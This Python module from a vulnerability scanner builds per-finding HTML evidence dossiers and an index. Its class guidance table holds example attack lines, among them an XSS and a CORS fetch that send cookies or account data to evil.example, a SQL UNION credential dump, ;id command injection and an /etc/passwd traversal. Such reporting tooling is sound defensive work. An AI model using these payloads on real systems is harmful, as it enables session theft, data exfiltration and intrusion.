#!/usr/bin/env python3
"""evidence.py — per-finding evidence DOSSIERS for Scan Suite+.

What the user asked for (2026-09-11): *"add shots of the code in original text the
results of the exploit and code in the HTML file with screen shots, allow code,
exploit code, how it was done, how to repeat it, what it does if exploited, how to
fix, a full summary, screen shots and html examples."*

So this is not the small proof card (capture.py already does that). This writes a
full HTML dossier PER FINDING containing:

  1. summary + severity/CVSS/CWE/confidence
  2. AFFECTED CODE, in original text, with the probe position highlighted
  3. EXPLOIT CODE (benign PoC) + the exact raw HTTP request + a copy-paste curl
  4. HOW IT WAS DONE (the probe, and why it indicates the flaw)
  5. HOW TO REPEAT (numbered steps)
  6. WHAT IT DOES IF EXPLOITED (impact)
  7. HOW TO FIX (guidance + bad/good code where a fix is code-shaped)
  8. SCREENSHOTS (the PNG cards capture.py made, embedded base64)
  plus an index.html with the full summary of every finding.

Scope: authorized targets only. Every dossier carries the banner, and the PoC is a
benign marker — this documents a finding, it does not weaponise it.

House rule for generated HTML here: __PLACEHOLDER__ + .replace(), never % and never
str.format() (both have broken on CSS/JS in this project).
"""
import base64
import datetime
import html
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

try:
    import knowledge as K
except Exception:
    K = None

AUTH_BANNER = ("Authorized testing only — run against systems you own or have written "
               "permission to test. Probes are benign markers; nothing here modifies "
               "the target or executes attacker code.")

# ------------------------------------------------------------------ class guidance
# key -> what it is / how the check worked / repro steps / impact / fix / code pair
GUIDE = {
    "xss": {
        "what": "Input from the request is copied into the HTML response without encoding, "
                "so the browser treats attacker-controlled text as markup.",
        "how": "A marker containing characters that survive no encoding transform "
               "(ss<rand><\">') was sent in the parameter. The response contained that "
               "marker RAW, which escaped output could never do. A reflected payload into "
               "an HTML context is the flaw; the marker is benign by design.",
        "repro": ["Request the affected URL with the parameter set to the PoC value.",
                  "View source (not the rendered page) and search for the marker text.",
                  "It appears as literal markup characters rather than &lt;/&gt; entities — that is the flaw."],
        "poc": "<script>alert(document.domain)</script>   <!-- what an attacker would send -->\n"
               "ss<rand><\">'                                     <!-- what the scan sent (benign) -->",
        "exploit_code": "GET /<path>?<param>=<script>document.location='//evil.example/x?c='+document.cookie</script>\n"
                        "Cookie: session=...            # the victim's cookie is what gets stolen\n"
                        "Host: <target>",
        "impact": "Script runs in the victim's browser with the site's origin: session cookies "
                  "and CSRF tokens can be read, requests forged as the user, the login form "
                  "replaced to harvest credentials, and internal pages fetched. A reflected "
                  "parameter needs a victim to click a crafted link; a stored parameter fires "
                  "for everyone who views the page.",
        "fix": "Encode on OUTPUT according to context (HTML body, attribute, JS, URL), never "
               "strip on input and hope. Use the framework's auto-escaping and stop "
               "hand-building HTML strings. Add a Content-Security-Policy without "
               "'unsafe-inline' as defence in depth, and set HttpOnly on session cookies.",
        "code": ("bad", "return '<div>' + request.args.get('q') + '</div>'",
                 "good", "from markupsafe import escape\nreturn '<div>' + escape(request.args.get('q')) + '</div>'"),
        "cwe": "CWE-79",
    },
    "sqli": {
        "what": "A parameter is concatenated into a database query, so the database engine "
                "parses user text as SQL.",
        "how": "A single quote plus a comment/'or' pattern was appended to the parameter. The "
               "response then contained a database error that was NOT present in the baseline "
               "for that page (induced, not pre-existing), which only happens when the engine "
               "is parsing our text as SQL.",
        "repro": ["Request the URL with the parameter ending in a single quote: <param>=test'",
                  "Compare with the same request without the quote.",
                  "The quote version returns a new database error / different result set; a "
                  "UNION-style payload can change which columns are returned."],
        "poc": "test' AND 1=1--            <!-- changes the WHERE clause -->\n"
               "test' UNION SELECT NULL,NULL--   <!-- adds rows to the result set -->",
        "exploit_code": "GET /<path>?<param>=x' UNION SELECT username,password FROM users-- \n"
                        "Host: <target>",
        "impact": "Read of any table the application's database user can see — user tables, "
                  "password hashes, tokens, customer records; with stacked writes, modification "
                  "or deletion of data; in some engines file read and command execution. This is "
                  "the top-severity web class because one endpoint usually means the whole database.",
        "fix": "Use parameterised queries (placeholders) for every value — never string "
               "concatenation or f-strings. Give the app a least-privilege database account. "
               "Turn detailed database errors off in production, and add allow-list validation "
               "for values that must be structural (column names, sort order).",
        "code": ("bad", 'q = "SELECT * FROM t WHERE name = \'" + name + "\'"',
                 "good", 'cur.execute("SELECT * FROM t WHERE name = ?", (name,))'),
        "cwe": "CWE-89",
    },
    "cmd_injection": {
        "what": "User input reaches a shell command, so shell metacharacters execute extra commands.",
        "how": "A `;echo <token>` payload was sent. The response contained the token WITHOUT the "
               "payload text beside it (raw or HTML-encoded) and without a preceding echo — i.e. "
               "the shell ran the command. A mere reflection of the payload does NOT count, which "
               "is the single biggest false positive in this toolchain.",
        "repro": ["Send the parameter with a benign echo payload: <param>=x;echo SS_MARKER",
                  "Look for SS_MARKER in the response body where the payload itself is absent.",
                  "Swap the echo for a harmless `id`/`whoami` command to confirm the execution context."],
        "poc": "x;echo SS_MARKER            <!-- benign proof the shell ran -->\n"
               "x;id                       <!-- which user the web server runs as -->",
        "exploit_code": "GET /<path>?<param>=x;id\nHost: <target>",
        "impact": "Command execution as the web-server user: read application config and "
                  "credentials, reach internal services and cloud metadata endpoints, pivot "
                  "inside the network, and usually escalate to full host compromise. Rated "
                  "complete-loss of confidentiality, integrity and availability.",
        "fix": "Do not build shell strings. Call the program directly with an argument array and "
               "no shell (subprocess with a list, shell=False; avoid os.system/os.popen). "
               "Allow-list the values that may be passed, drop privileges, and run the service "
               "in a sandbox/container with a read-only filesystem.",
        "code": ("bad", 'os.system("ping -c 1 " + host)',
                 "good", 'subprocess.run(["ping", "-c", "1", host], shell=False, check=True)'),
        "cwe": "CWE-78",
    },
    "ttsi": {
        "what": "Template syntax in user input is evaluated by the server-side template engine.",
        "how": "A `{{7*7}}` payload was sent and the response contained 49 that was not in the "
               "baseline body — arithmetic the template engine performed.",
        "repro": ["Send <param>={{7*7}} and look for 49 in the response.",
                  "Send {{7*'7'}} to identify the engine family.",
                  "Do NOT escalate to object traversal; report it and let the owner confirm."],
        "poc": "{{7*7}}        <!-- arithmetic performed server-side -->\n{{7*'7'}}       <!-- engine fingerprint -->",
        "exploit_code": "GET /<path>?<param>={{7*7}}\nHost: <target>",
        "impact": "Server-side template injection escalates from arithmetic to reading server "
                  "variables, files and sometimes executing commands — effectively remote code "
                  "execution when the engine exposes its object graph.",
        "fix": "Never render user input as template source. Pass it as data (context variables) "
               "and let the engine escape it; sandbox the engine if it supports it; validate "
               "input against an allow-list.",
        "code": ("bad", 'return render_template_string("Hello " + name)',
                 "good", 'return render_template_string("Hello {{ name }}", name=name)'),
        "cwe": "CWE-1336",
    },
    "path_traversal": {
        "what": "A filename parameter is used without normalisation, so ../ escapes the intended folder.",
        "how": "A ../.. payload targeting a known file was sent; the response contained real file "
               "CONTENT (e.g. root:x:0:0:), not merely HTTP 200 — a status code alone is not evidence.",
        "repro": ["Request <param>=../../../../etc/passwd (or the platform equivalent).",
                  "Check the body for real file contents, not a generic page.",
                  "Confirm the file exists for normal users too, so the read is attributable to the parameter."],
        "poc": "../../../../etc/passwd\n..\\..\\..\\windows\\win.ini",
        "exploit_code": "GET /<path>?file=../../../../etc/passwd\nHost: <target>",
        "impact": "Read of files the web user can access: config with database and API credentials, "
                  "SSH keys, session stores, source code. Combined with upload or log paths it "
                  "becomes code execution.",
        "fix": "Resolve the requested path against a fixed base directory and verify the result is "
               "still inside it (os.path.realpath + commonpath). Better: serve files by opaque ID "
               "from a database, not by client-supplied path. Run the service with no read access "
               "to anything it does not need.",
        "code": ("bad", 'open(os.path.join(BASE, request.args["file"])).read()',
                 "good", 'p = os.path.realpath(os.path.join(BASE, request.args["file"]))\n'
                         'if os.path.commonpath([BASE, p]) != BASE: abort(403)\nreturn open(p).read()'),
        "cwe": "CWE-22",
    },
    "api_secret": {
        "what": "A credential is exposed in content served to clients.",
        "how": "The response contained a string matching the shape of a live key (and it is not a "
               "documentation placeholder). It is reported as an indicator to rotate and confirm — "
               "any key that has been in a response should be treated as compromised.",
        "repro": ["Fetch the reported URL.", "Locate the matched string in the body.",
                  "If it is a real key, rotate it in the issuing service's console."],
        "poc": "curl -s <url> | grep -E 'AKIA|sk-|AIza|ghp_'",
        "exploit_code": "# Once a key is exposed, anyone can call the API it belongs to:\n"
                        "curl -H 'Authorization: Bearer <exposed-key>' https://api.<service>/v1/<endpoint>",
        "impact": "Depends on the key: billing abuse, data exfiltration, account takeover or full "
                  "infrastructure control for cloud keys. Exposure in a client bundle means every "
                  "visitor is a holder of it.",
        "fix": "Rotate the key now, keep secrets server-side, inject them at runtime from a secret "
               "manager, and add a pre-commit scan plus build-time secret detection so it cannot recur.",
        "code": ("bad", 'const API_KEY = "sk-live-...."   // ships to every browser',
                 "good", '# server-side only\nkey = os.environ["API_KEY"]'),
        "cwe": "CWE-798",
    },
    "api_cors": {
        "what": "The API allows cross-origin reads, so any website can read responses as the visitor.",
        "how": "The response carried an Access-Control-Allow-Origin of * (or reflected the request "
               "origin) on a data endpoint, optionally with credentials allowed.",
        "repro": ["Send an Origin header from an unrelated host: Origin: https://evil.example",
                  "Read the Access-Control-Allow-Origin/Allow-Credentials response headers.",
                  "If credentials are allowed with a reflected origin, any site can read the API as the victim."],
        "poc": "Origin: https://evil.example",
        "exploit_code": "fetch('https://<target>/<api-path>', {credentials:'include'})\n"
                        "  .then(r => r.json()).then(d => navigator.sendBeacon('//evil.example', JSON.stringify(d)))",
        "impact": "A logged-in user visiting any attacker page has their account data read and "
                  "exfiltrated silently, including private records and tokens.",
        "fix": "Allow-list exact trusted origins; never reflect arbitrary origins; do not combine "
               "Allow-Credentials with a wildcard or reflection. Require a custom header/token for "
               "state-changing calls.",
        "code": ("bad", 'resp.headers["Access-Control-Allow-Origin"] = request.headers.get("Origin")',
                 "good", 'if origin in TRUSTED: resp.headers["Access-Control-Allow-Origin"] = origin'),
        "cwe": "CWE-942",
    },
    "open_redirect": {
        "what": "A redirect target is taken from user input, so a link on the trusted domain can "
                "send visitors anywhere.",
        "how": "An off-site host was placed in the redirect parameter and appeared in the Location "
               "header of the response — the browser will follow it.",
        "repro": ["Request <param>=https://evil.example", "Inspect the Location header."],
        "poc": "?next=https://evil.example",
        "exploit_code": "https://<target>/login?next=https://evil.example      # phishing link on a trusted domain",
        "impact": "Credential phishing with a trustworthy-looking URL and OAuth token leakage "
                  "(if a token is delivered to the redirect target). Low alone, high in a login flow.",
        "fix": "Redirect only to relative paths or an allow-list of hosts; never to a raw parameter.",
        "code": ("bad", 'return redirect(request.args["next"])',
                 "good", 'nxt = request.args["next"]\nreturn redirect(nxt if nxt.startswith("/") else "/")'),
        "cwe": "CWE-601",
    },
    "headers": {
        "what": "A security response header is missing.",
        "how": "Fetched the URL and compared the response headers against the expected set. This is "
               "a hygiene observation (confidence: likely), not an exploit on its own.",
        "repro": ["curl -sI <url>", "Compare against the expected header list."],
        "poc": "curl -sI <url>",
        "exploit_code": "# No exploit: this is defence-in-depth. It becomes reachable when combined\n"
                        "# with a real injection point (e.g. missing CSP lets an XSS fire freely).",
        "impact": "Individually low. Missing CSP removes the safety net that would contain an XSS; "
                  "missing HSTS allows downgrade to plaintext; missing X-Frame-Options allows framing.",
        "fix": "Add Content-Security-Policy (no 'unsafe-inline'), Strict-Transport-Security, "
               "X-Content-Type-Options: nosniff, Referrer-Policy and X-Frame-Options (or "
               "frame-ancestors) at the edge.",
        "cwe": "CWE-693",
    },
    "code_secret": {
        "what": "A credential or private key is committed in source.",
        "how": "A high-confidence secret pattern (AWS/GitHub/Slack/OpenAI/Stripe/Google key shape, "
               "PEM private key, JWT) was found in a file. Placeholders are excluded, but 'test' "
               "keys are not — test-mode Stripe/Google keys are real credentials.",
        "repro": ["Open the reported file at the reported line.",
                  "Confirm the value is live in the issuing service.",
                  "Rotate it, then remove it from history (a rewrite, not just a new commit)."],
        "poc": "grep -rnE 'AKIA[0-9A-Z]{16}|sk-[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_-]{35}' .",
        "exploit_code": "# A committed key is usable by anyone who can read the repo or a build artefact:\n"
                        "curl -H 'Authorization: Bearer <key>' https://api.<service>/v1/me",
        "impact": "Direct access to whatever the key protects — cloud resources and billing, source "
                  "control, mail, payments. Git history means it stays exposed after deletion.",
        "fix": "Rotate immediately; move secrets to a manager/environment; add a secret scanner to "
               "pre-commit and CI; rewrite history where the repo is shared.",
        "cwe": "CWE-798",
    },
}

DEFAULT_GUIDE = {
    "what": "The scan flagged this class of issue at the location below.",
    "how": "Detected by the probe described in the evidence section; see the confidence field for "
           "whether an active test confirmed it or it is a static observation.",
    "repro": ["Reproduce with the request shown below.", "Compare against the baseline response."],
    "poc": "(benign probe — see the evidence section)",
    "exploit_code": "# No exploitation steps are generated for this class by the scanner.",
    "impact": "Assess from the severity rating below and the data the endpoint can reach.",
    "fix": "Apply the guidance in the finding's fix note.",
    "cwe": "CWE-693",
}


def _guide(key):
    g = GUIDE.get(key)
    base = dict(g) if g else dict(DEFAULT_GUIDE)
    # Pull the app's own catalogue for the fix + CWE. THIS build names it
    # knowledge.FINDINGS (severity, title, remediation, CWE); other builds in this
    # toolchain call the same map KNOWLEDGE — accept both (the first version only
    # tried KNOWLEDGE and every dossier failed with AttributeError).
    if K is not None:
        for attr in ("FINDINGS", "KNOWLEDGE"):
            cat = getattr(K, attr, None)
            if not isinstance(cat, dict):
                continue
            ent = cat.get(key)
            if not ent:
                break
            try:
                if not g and len(ent) > 1 and ent[1]:
                    base["what"] = ent[1]
                if len(ent) > 2 and ent[2]:
                    base["fix"] = ent[2]
                if len(ent) > 3 and ent[3]:
                    base["cwe"] = ent[3]
            except Exception:
                pass
            break
    if not base.get("cwe"):
        base["cwe"] = "CWE-693"
    return base


# ------------------------------------------------------------------ html rendering
DOSSIER = """<!doctype html><html lang="en"><head>
<!-- gc-theme -->
<link rel="stylesheet" href="gc-theme.css">
<meta charset="utf-8">
<title>__TITLE__ — Scan Suite+ evidence</title><style>
:root{--bg:#0b0f14;--card:#121821;--line:#2a3341;--fg:#e6edf3;--dim:#93a4b8;--acc:#00ff8c;
--crit:#ff4d4d;--high:#ff8c42;--med:#ffd166;--low:#57d1ff;--mono:Consolas,Menlo,monospace}
*{box-sizing:border-box}
body{background:var(--bg);color:var(--fg);font:14px/1.6 -apple-system,Segoe UI,Roboto,sans-serif;margin:0;padding:26px}
.wrap{max-width:1080px;margin:0 auto}
h1{font-size:21px;margin:0 0 6px}
h2{font-size:14px;text-transform:uppercase;letter-spacing:.6px;color:var(--acc);margin:26px 0 8px;
border-bottom:1px solid var(--line);padding-bottom:6px}
.meta{color:var(--dim);font-size:12.5px}
.banner{background:#2a1d00;border:1px solid #f0a500;color:#ffd88a;padding:9px 13px;border-radius:8px;
font-size:12px;margin:14px 0}
.badges{margin:12px 0}
.badge{display:inline-block;padding:2px 10px;border-radius:20px;font-size:11.5px;margin-right:6px;
border:1px solid var(--line);color:var(--dim)}
.badge.sev{color:#0b0f14;font-weight:700;border:0}
.sev-CRITICAL{background:var(--crit)}.sev-HIGH{background:var(--high)}.sev-MEDIUM{background:var(--med)}
.sev-LOW{background:var(--low)}.sev-INFO{background:var(--dim)}
.box{background:var(--card);border:1px solid var(--line);border-radius:10px;padding:14px;margin:10px 0}
pre{background:#0d1117;border:1px solid var(--line);border-radius:8px;padding:12px;overflow:auto;
font:12.5px/1.5 var(--mono);white-space:pre-wrap;word-break:break-word;margin:8px 0 0}
code{font-family:var(--mono);background:#0d1117;border:1px solid var(--line);border-radius:4px;padding:1px 5px;font-size:12.5px}
mark{background:#7a1010;color:#fff;padding:0 2px}
table{width:100%;border-collapse:collapse;font-size:13px}
th,td{text-align:left;padding:6px 8px;border-bottom:1px solid var(--line);vertical-align:top}
th{color:var(--dim);font-size:11px;text-transform:uppercase;letter-spacing:.4px}
ol,ul{padding-left:22px}
img.shot{max-width:100%;border:1px solid var(--line);border-radius:8px;margin:8px 0}
.two{display:flex;gap:12px;flex-wrap:wrap}.two>div{flex:1;min-width:300px}
.bad-lbl{color:var(--crit);font-size:11px;text-transform:uppercase}
.good-lbl{color:var(--acc);font-size:11px;text-transform:uppercase}
.cwehead{font-size:14px;margin-bottom:2px}
.cwemeta{color:var(--dim);font-size:11.5px;margin:4px 0}
.cweext{color:var(--fg);opacity:.85;font-size:13px}
.cwemit{color:var(--acc);font-size:11px;text-transform:uppercase;letter-spacing:.5px;margin-top:8px}
.cwe-list{margin:0;padding-left:18px}
.foot{margin-top:30px;color:#484f58;font-size:11.5px}
</style></head><body><div class="wrap">
<h1>__TITLE__</h1>
<div class="meta">Scan Suite+ evidence dossier · finding #__IDX__ · target <code>__TARGET__</code> · generated __WHEN__</div>
<div class="banner">__BANNER__</div>
<div class="badges">__BADGES__</div>

<h2>1 · Summary</h2>
<div class="box">__SUMMARY__</div>

<h2>2 · Affected code — original text</h2>
<div class="box"><div class="meta">__CODE_WHERE__</div><pre>__AFFECTED_CODE__</pre></div>

<h2>3 · Exploit code (benign proof of concept)</h2>
<div class="box"><div class="meta">What the probe sent — no live exploitation, just markers:</div>
<pre>__POC__</pre>
<div class="meta" style="margin-top:12px">What an attacker would send instead:</div>
<pre>__EXPLOIT_CODE__</pre>
<div class="meta" style="margin-top:12px">Raw request:</div>
<pre>__RAW_REQ__</pre>
<div class="meta" style="margin-top:12px">Repeat it from a shell:</div>
<pre>__CURL__</pre></div>

<h2>4 · How it was done</h2>
<div class="box">__HOW__</div>

<h2>5 · How to repeat it</h2>
<div class="box"><ol>__REPRO__</ol></div>

<h2>6 · What it does if exploited</h2>
<div class="box">__IMPACT__</div>

<h2>7 · How to fix it</h2>
<div class="box">__FIX____FIX_CODE__</div>

<h2>8 · Screenshots</h2>
<div class="box">__SHOTS__</div>

<h2>9 · Scoring &amp; references</h2>
<div class="box"><table><tr><th>Field</th><th>Value</th></tr>__SCORE_ROWS__</table></div>

<h2>10 · CWE definition — what this weakness class actually is</h2>
__CWE_DEF__

<div class="foot">Generated by Scan Suite+ · evidence is the scanner's own request/response, not a
screen recording of a desktop · findings marked <em>likely</em> are static observations to confirm
by hand.<br>__BANNER__</div>
</div></body></html>"""


def _badges(f):
    sev = str(f.get("sev", "INFO")).upper()
    bits = ['<span class="badge sev sev-%s">%s</span>' % (sev, html.escape(sev))]
    if f.get("confidence"):
        bits.append('<span class="badge">confidence: %s</span>' % html.escape(str(f["confidence"])))
    if f.get("cwe") or _guide(f.get("key", "")).get("cwe"):
        cwe = f.get("cwe") or _guide(f.get("key", ""))["cwe"]
        bits.append('<span class="badge">%s</span>' % html.escape(str(cwe)))
    if f.get("cvss"):
        bits.append('<span class="badge">CVSS %.1f %s</span>' % (float(f["cvss"]), html.escape(str(f.get("rating", "")))))
    return "".join(bits)


def _score_rows(f):
    g = _guide(f.get("key", ""))
    cwe = f.get("cwe") or g.get("cwe") or ""
    num = cwe.split("-")[-1] if cwe else ""
    rows = [("Finding class", str(f.get("key", ""))),
            ("Where", "%s%s" % (f.get("url", "?"), (" (%s)" % f["where"]) if f.get("where") else "")),
            ("Severity", str(f.get("sev", ""))),
            ("Confidence", str(f.get("confidence", "likely"))),
            ("CWE", ("%s — https://cwe.mitre.org/data/definitions/%s.html" % (cwe, num)) if cwe else "n/a"),
            ("CVSS v3.1", ("%.1f %s — %s" % (float(f["cvss"]), f.get("rating", ""), f.get("vector", "")))
             if f.get("cvss") else "not scored"),
            ("Attack path", str(f.get("path", "")) or "—"),
            ("Evidence", str(f.get("evidence", "")) or "—"),
            ("Note", str(f.get("extra", "")) or "—")]
    return "".join("<tr><td>%s</td><td>%s</td></tr>" % (html.escape(a), html.escape(b)) for a, b in rows)


def _focus_code(body, needle, span=900):
    """Window the response around the probe so section 2 shows the real code context."""
    if not body:
        return "(no response body captured for this finding)"
    text = re.sub(r"<style[^>]*>.*?</style>", " ", body, flags=re.S | re.I)
    text = re.sub(r"<script[^>]*>.*?</script>", " ", text, flags=re.S | re.I)
    text = re.sub(r"\n{3,}", "\n\n", text)
    at = text.find(needle) if needle else -1
    if at < 0:
        at = 0
    lo, hi = max(0, at - span // 2), min(len(text), at + span)
    chunk = text[lo:hi]
    esc = html.escape(chunk)
    if needle:
        esc = esc.replace(html.escape(needle),
                          '<mark>%s</mark>' % html.escape(needle))
    return esc


def write_dossier(f, idx, target, shots=None, out_dir=None, body=None):
    """Write one dossier HTML. Returns the path (or None if it could not be written)."""
    import capture
    out_dir = out_dir or os.path.join(capture.shots_dir(), "dossiers")
    os.makedirs(out_dir, exist_ok=True)
    g = _guide(f.get("key", ""))
    key = re.sub(r"[^a-z0-9_]+", "_", str(f.get("key", "finding")).lower())
    name = "%02d_%s.html" % (idx, key)
    path = os.path.join(out_dir, name)

    payload = str(f.get("payload") or "")
    url = str(f.get("url") or "")
    where = str(f.get("where") or "")
    fix_code = ""
    if g.get("code"):
        bad_lbl, bad, good_lbl, good = g["code"]
        fix_code = ('<div class="two"><div><div class="bad-lbl">vulnerable</div><pre>%s</pre></div>'
                    '<div><div class="good-lbl">fixed</div><pre>%s</pre></div></div>'
                    % (html.escape(bad), html.escape(good)))

    shots_html = []
    for s in (shots or []):
        p = s if isinstance(s, str) else (s.get("path") or "")
        if not p or not os.path.exists(p):
            continue
        try:
            if os.path.getsize(p) < 3000:          # a failed headless render
                continue
            with open(p, "rb") as fh:
                b64 = base64.b64encode(fh.read()).decode()
            shots_html.append('<div class="meta">%s</div><img class="shot" alt="evidence" src="data:image/png;base64,%s">'
                              % (html.escape(os.path.basename(p)), b64))
        except Exception:
            continue
    if not shots_html:
        shots_html.append('<div class="meta">No screenshot for this finding — either the scan ran '
                          'with capture disabled, or headless Chrome was unavailable. The code and '
                          'request above are the evidence.</div>')

    raw_req = ("%s %s HTTP/1.1\nHost: %s\nUser-Agent: ScanSuite+ (authorized probe)\n"
               "Accept: */*" % (str(f.get("method") or "GET"), url or "/",
                                re.sub(r"^https?://", "", target or "").split("/")[0]))
    if payload:
        raw_req += "\n\n(payload carried in the parameter shown in section 3)"

    # CWE definition from the bundled MITRE catalog (cwe_catalog.py)
    cwe_id = f.get("cwe") or _guide(f.get("key", "")).get("cwe") or ""
    try:
        import cwe_catalog
        cwe_def = cwe_catalog.render_html(cwe_id) if cwe_id else \
            '<div class="box"><div class="cwemeta">No CWE class mapped for this finding.</div></div>'
    except Exception as e:
        cwe_def = ('<div class="box"><div class="cwemeta">CWE catalog unavailable (%s). '
                   'See https://cwe.mitre.org/</div></div>' % html.escape(str(e)[:80]))

    page = (DOSSIER
            .replace("__TITLE__", html.escape(str(f.get("title") or f.get("key") or "Finding")))
            .replace("__IDX__", str(idx))
            .replace("__TARGET__", html.escape(str(target)))
            .replace("__WHEN__", datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
            .replace("__BANNER__", html.escape(AUTH_BANNER))
            .replace("__BADGES__", _badges(f))
            .replace("__SUMMARY__", html.escape(str(g.get("what", ""))) + "<br><br>"
                     + html.escape(str(f.get("title") or "")) + " at "
                     + "<code>%s</code>" % html.escape(url or "?"))
            .replace("__CODE_WHERE__", ("Location: <code>%s</code>%s — the response text around the probe"
                                        % (html.escape(url or "?"), (" · %s" % html.escape(where)) if where else "")))
            .replace("__AFFECTED_CODE__", _focus_code(body, payload))
            .replace("__POC__", html.escape(str(g.get("poc", ""))))
            .replace("__EXPLOIT_CODE__", html.escape(str(g.get("exploit_code", ""))))
            .replace("__RAW_REQ__", html.escape(raw_req))
            .replace("__CURL__", html.escape("curl -sS -i %s" % (url or "<url>")))
            .replace("__HOW__", html.escape(str(g.get("how", ""))))
            .replace("__REPRO__", "".join("<li>%s</li>" % html.escape(str(s)) for s in g.get("repro", [])))
            .replace("__IMPACT__", html.escape(str(g.get("impact", ""))))
            .replace("__FIX__", html.escape(str(g.get("fix", ""))) + fix_code)
            .replace("__FIX_CODE__", "")
            .replace("__SHOTS__", "".join(shots_html))
            .replace("__SCORE_ROWS__", _score_rows(f))
            .replace("__CWE_DEF__", cwe_def))
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(page)
    return path


INDEX = """<!doctype html><html><head><meta charset="utf-8"><title>Scan Suite+ — evidence index</title>
<style>
body{background:#0b0f14;color:#e6edf3;font:14px/1.6 -apple-system,Segoe UI,Roboto,sans-serif;margin:0;padding:26px}
.wrap{max-width:1150px;margin:0 auto}
h1{font-size:21px;margin:0 0 4px}h2{font-size:13px;text-transform:uppercase;letter-spacing:.6px;color:#00ff8c;margin:24px 0 8px;border-bottom:1px solid #2a3341;padding-bottom:6px}
.meta{color:#93a4b8;font-size:12.5px}
.banner{background:#2a1d00;border:1px solid #f0a500;color:#ffd88a;padding:9px 13px;border-radius:8px;font-size:12px;margin:14px 0}
table{width:100%;border-collapse:collapse;font-size:13px}
th,td{text-align:left;padding:7px 9px;border-bottom:1px solid #2a3341;vertical-align:top}
th{color:#93a4b8;font-size:11px;text-transform:uppercase;letter-spacing:.4px}
tr:hover td{background:#121821}
a{color:#57d1ff;text-decoration:none}a:hover{text-decoration:underline}
.sev{display:inline-block;padding:2px 9px;border-radius:20px;font-size:11px;font-weight:700;color:#0b0f14}
.CRITICAL{background:#ff4d4d}.HIGH{background:#ff8c42}.MEDIUM{background:#ffd166}.LOW{background:#57d1ff}.INFO{background:#93a4b8}
.cards{display:flex;gap:12px;flex-wrap:wrap}
.card{background:#121821;border:1px solid #2a3341;border-radius:10px;padding:12px 16px;min-width:120px}
.k{color:#93a4b8;font-size:11px;text-transform:uppercase;letter-spacing:.4px}.v{font-size:22px;font-weight:600;margin-top:2px}
.foot{margin-top:30px;color:#484f58;font-size:11.5px}
code{font-family:Consolas,monospace;background:#0d1117;border:1px solid #2a3341;border-radius:4px;padding:1px 5px;font-size:12px}
</style></head><body><div class="wrap">
<h1>Scan Suite+ — evidence index</h1>
<div class="meta">Target <code>__TARGET__</code> · generated __WHEN__ · __N__ finding(s) with a dossier</div>
<div class="banner">__BANNER__</div>
<div class="cards">__CARDS__</div>
<h2>Findings</h2>
<table><tr><th>#</th><th>Severity</th><th>Class</th><th>Where</th><th>Confidence</th><th>CVSS</th><th>Dossier</th></tr>
__ROWS__</table>
<h2>Full summary</h2>
<div class="meta">__SUMMARY__</div>
<div class="foot">Each dossier contains: affected code in original text, exploit code, how it was
done, how to repeat it, what it does if exploited, how to fix it, screenshots and scoring.<br>__BANNER__</div>
</div></body></html>"""


def write_dossiers(target, findings, evidence=None, shots=None, out_dir=None):
    """Write one dossier per finding plus an index. Returns (paths, index_path)."""
    import capture
    out_dir = out_dir or os.path.join(capture.shots_dir(), "dossiers")
    os.makedirs(out_dir, exist_ok=True)
    # Clear dossiers from previous runs: numbering restarts at 01 each scan, so
    # without this a folder keeps stale 01_*.html files from an older scan and the
    # index links to a mix of runs.
    for old in os.listdir(out_dir):
        if re.match(r"^\d+_.*\.html$", old):
            try:
                os.remove(os.path.join(out_dir, old))
            except Exception:
                pass
    body_by_url = {}
    for ev in (evidence or []):
        u = ev.get("url")
        if u:
            body_by_url[u] = ev.get("body") or ev.get("snippet") or ""

    paths = []
    for i, f in enumerate(findings or [], 1):
        shot = f.get("proof") or f.get("shot")
        shots_i = [shot] if shot else (shots or [])[:1]
        body = body_by_url.get(f.get("url"), "")
        p = write_dossier(f, i, target, shots=shots_i, out_dir=out_dir, body=body)
        if p:
            paths.append(p)

    counts = {}
    for f in (findings or []):
        counts[str(f.get("sev", "INFO")).upper()] = counts.get(str(f.get("sev", "INFO")).upper(), 0) + 1
    cards = "".join('<div class="card"><div class="k">%s</div><div class="v">%d</div></div>' % (k, v)
                    for k, v in sorted(counts.items()))
    cards += ('<div class="card"><div class="k">total</div><div class="v">%d</div></div>' % len(findings or []))
    rows = []
    for i, f in enumerate(findings or [], 1):
        sev = str(f.get("sev", "INFO")).upper()
        link = os.path.basename(paths[i - 1]) if i <= len(paths) else ""
        rows.append("<tr><td>%d</td><td><span class='sev %s'>%s</span></td><td>%s</td>"
                    "<td><code>%s</code></td><td>%s</td><td>%s</td><td>%s</td></tr>"
                    % (i, sev, sev, html.escape(str(f.get("key", ""))),
                       html.escape(str(f.get("url", ""))[:70]), html.escape(str(f.get("confidence", "likely"))),
                       ("%.1f" % float(f["cvss"])) if f.get("cvss") else "—",
                       ('<a href="%s">open dossier</a>' % link) if link else "—"))
    summary = ("%d finding(s): %s. Class guidance, reproduction steps, impact and remediation for "
               "each are in the linked dossier." %
               (len(findings or []), ", ".join("%s %d" % (k, v) for k, v in sorted(counts.items()))))
    idx = (INDEX.replace("__TARGET__", html.escape(str(target)))
           .replace("__WHEN__", datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
           .replace("__N__", str(len(findings or [])))
           .replace("__BANNER__", html.escape(AUTH_BANNER))
           .replace("__CARDS__", cards)
           .replace("__ROWS__", "".join(rows) or "<tr><td colspan='7'>no findings</td></tr>")
           .replace("__SUMMARY__", html.escape(summary)))
    index_path = os.path.join(out_dir, "index.html")
    with open(index_path, "w", encoding="utf-8") as fh:
        fh.write(idx)
    return paths, index_path


if __name__ == "__main__":
    # Self-check: build dossiers from a synthetic finding so the template can be
    # eyeballed without running a scan. Never writes outside the app folder.
    demo = [{"key": "xss", "sev": "HIGH", "title": "Reflected input in response (possible XSS)",
             "url": "http://127.0.0.1:8138/xss?q=ss1234<\">'", "where": "parameter q",
             "confidence": "verified", "cvss": 6.1, "rating": "MEDIUM",
             "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", "cwe": "CWE-79",
             "path": "Run script in a victim's session", "evidence": "marker returned raw",
             "payload": "ss1234<\">'"}]
    body = '<html><body><h1>Search</h1><div>You searched for: ss1234<">\'</div></body></html>'
    paths, idx = write_dossiers("http://127.0.0.1:8138", demo, evidence=[{"url": demo[0]["url"], "body": body}])
